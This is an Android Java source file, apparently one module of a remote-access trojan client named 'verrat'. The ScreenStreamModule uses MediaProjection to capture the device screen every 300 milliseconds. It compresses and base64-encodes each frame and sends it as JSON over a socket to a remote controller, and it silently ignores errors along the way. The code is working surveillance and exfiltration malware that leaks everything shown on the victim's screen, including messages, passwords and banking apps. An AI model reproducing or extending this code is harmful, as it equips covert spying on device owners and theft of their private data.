package com.verrat.client.modules;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Handler;
import android.os.Looper;
import android.util.Base64;
import android.util.DisplayMetrics;
import android.view.WindowManager;

import com.verrat.client.utils.SocketClient;

import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.nio.ByteBuffer;

public class ScreenStreamModule {
    private final Context ctx;
    private MediaProjection projection;
    private VirtualDisplay virtualDisplay;
    private ImageReader imageReader;
    private volatile boolean streaming = false;
    private final Handler handler = new Handler(Looper.getMainLooper());

    // Store intent result from MediaProjection permission grant
    private static int sResultCode;
    private static Intent sResultData;

    public static void setProjectionResult(int resultCode, Intent data) {
        sResultCode = resultCode;
        sResultData = data;
    }

    public ScreenStreamModule(Context ctx) {
        this.ctx = ctx;
    }

    public void startStreaming() {
        if (streaming || sResultData == null) return;
        streaming = true;
        DisplayMetrics dm = new DisplayMetrics();
        WindowManager wm = (WindowManager) ctx.getSystemService(Context.WINDOW_SERVICE);
        wm.getDefaultDisplay().getRealMetrics(dm);

        int width  = dm.widthPixels;
        int height = dm.heightPixels;
        int dpi    = dm.densityDpi;

        MediaProjectionManager mpm =
            (MediaProjectionManager) ctx.getSystemService(Context.MEDIA_PROJECTION_SERVICE);
        projection = mpm.getMediaProjection(sResultCode, sResultData);

        imageReader = ImageReader.newInstance(width, height, PixelFormat.RGBA_8888, 2);
        virtualDisplay = projection.createVirtualDisplay(
            "verrat_screen", width, height, dpi,
            DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
            imageReader.getSurface(), null, handler
        );

        handler.postDelayed(this::captureAndSend, 500);
    }

    private void captureAndSend() {
        if (!streaming) return;
        try (Image image = imageReader.acquireLatestImage()) {
            if (image != null) {
                Image.Plane[] planes = image.getPlanes();
                ByteBuffer buffer = planes[0].getBuffer();
                int px = planes[0].getPixelStride();
                int rw = planes[0].getRowStride();
                int pw = rw / px;
                Bitmap bmp = Bitmap.createBitmap(pw, image.getHeight(), Bitmap.Config.ARGB_8888);
                bmp.copyPixelsFromBuffer(buffer);
                ByteArrayOutputStream baos = new ByteArrayOutputStream();
                bmp.compress(Bitmap.CompressFormat.JPEG, 30, baos);
                String b64 = Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP);
                JSONObject obj = new JSONObject();
                obj.put("type", "screen_frame");
                obj.put("frame", b64);
                SocketClient.emitData(obj.toString());
                bmp.recycle();
            }
        } catch (Exception ignored) {}
        if (streaming) handler.postDelayed(this::captureAndSend, 300);
    }

    public void stopStreaming() {
        streaming = false;
        if (virtualDisplay != null) { virtualDisplay.release(); virtualDisplay = null; }
        if (projection    != null) { projection.stop();         projection    = null; }
    }
}
